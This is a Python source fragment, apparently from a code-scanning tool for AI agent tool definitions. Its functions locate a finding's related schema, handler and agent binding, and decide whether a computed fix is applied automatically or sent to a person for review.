    fx = {"file": f["file"], "line": f["line"], "old_sha256": hashlib.sha256(old.encode()).hexdigest(), "new": new}
    if review:
        fx["_review"] = review
    return fx


def related_locations(idx: Index, f: dict) -> list[dict]:
    """Places that change together with this finding's fix: the tool's registration or schema, its handler, and
    where it's bound to an agent."""
    if not f.get("tool"):
        return []
    recs = [r for r in idx.tools if r.name == f["tool"] and
            (r.file == f["file"] or (getattr(r, "handler_at", None) or ("",))[0] == f["file"])]
    recs = recs or [r for r in idx.tools if r.name == f["tool"]]
    here = f"{f['file']}:{f['line']}"
    out = []
    for r in recs[:2]:
        sa = getattr(r, "schema_at", None)
        if sa:
            out.append({"role": "schema", "where": f"{sa[0]}:{sa[1]}"})
        dz = getattr(r, "dispatch_at", None)
        out.append({"role": "dispatch" if dz == (r.file, r.line) else "registration", "where": f"{r.file}:{r.line}"})
        h = getattr(r, "handler_at", None)
        if h:
            out.append({"role": "handler", "where": f"{h[0]}:{h[1]}"})
        if dz and dz != (r.file, r.line):
            out.append({"role": "dispatch", "where": f"{dz[0]}:{dz[1]}"})
        names = {r.name, (r.handler or "").split(".")[-1]}
        for b in _bindings(idx):
            if b["names"] & names:
                out.append({"role": "bound to agent", "where": f"{b['file']}:{b['line']}"})
    seen, uniq = {here}, []
    for x in out:
        if x["where"] not in seen:
            seen.add(x["where"])
            uniq.append(x)
    return uniq


def remediation(idx: Index, f: dict) -> dict:
    """autonomy / draft / change_class for this instance, its deterministic fix, and related locations. A rule's
    `agent` autonomy holds only where the fixer produced an edit; elsewhere the instance is `human`."""
    m = fix_meta(f["rule"])
    out = {"autonomy": m["autonomy"], "autonomy_reason": m["why"], "draft": m["draft"],
           "change_class": m["change_class"]}
    if m["draft"] == "deterministic" or f["rule"] in REVIEW_RULES:
        fx = deterministic_fix(idx, f)
        if fx and fx.get("_review"):
            risk = REVIEW_RISK[fx.pop("_review")]
            out.update(fix=fx, autonomy="human", draft="deterministic", review_risk=risk,
                       autonomy_reason="the skill computed the exact edit, but it can break something legitimate: "
                                       "a person approves this one (review_risk)")
        elif fx:
            out["fix"] = fx
        elif m["draft"] != "deterministic":
            pass  # a rule a person drafts, and this instance has no exact edit either
        else:
            out.update(autonomy="human", draft="agent", autonomy_reason="this instance isn't one the "
                       "deterministic fixer handles (a multi-line call, an explicit opt-out, or the result "
                       "wouldn't parse); a person reviews the change")
    rel = related_locations(idx, f)
    if rel:
        out["related"] = rel
    return out
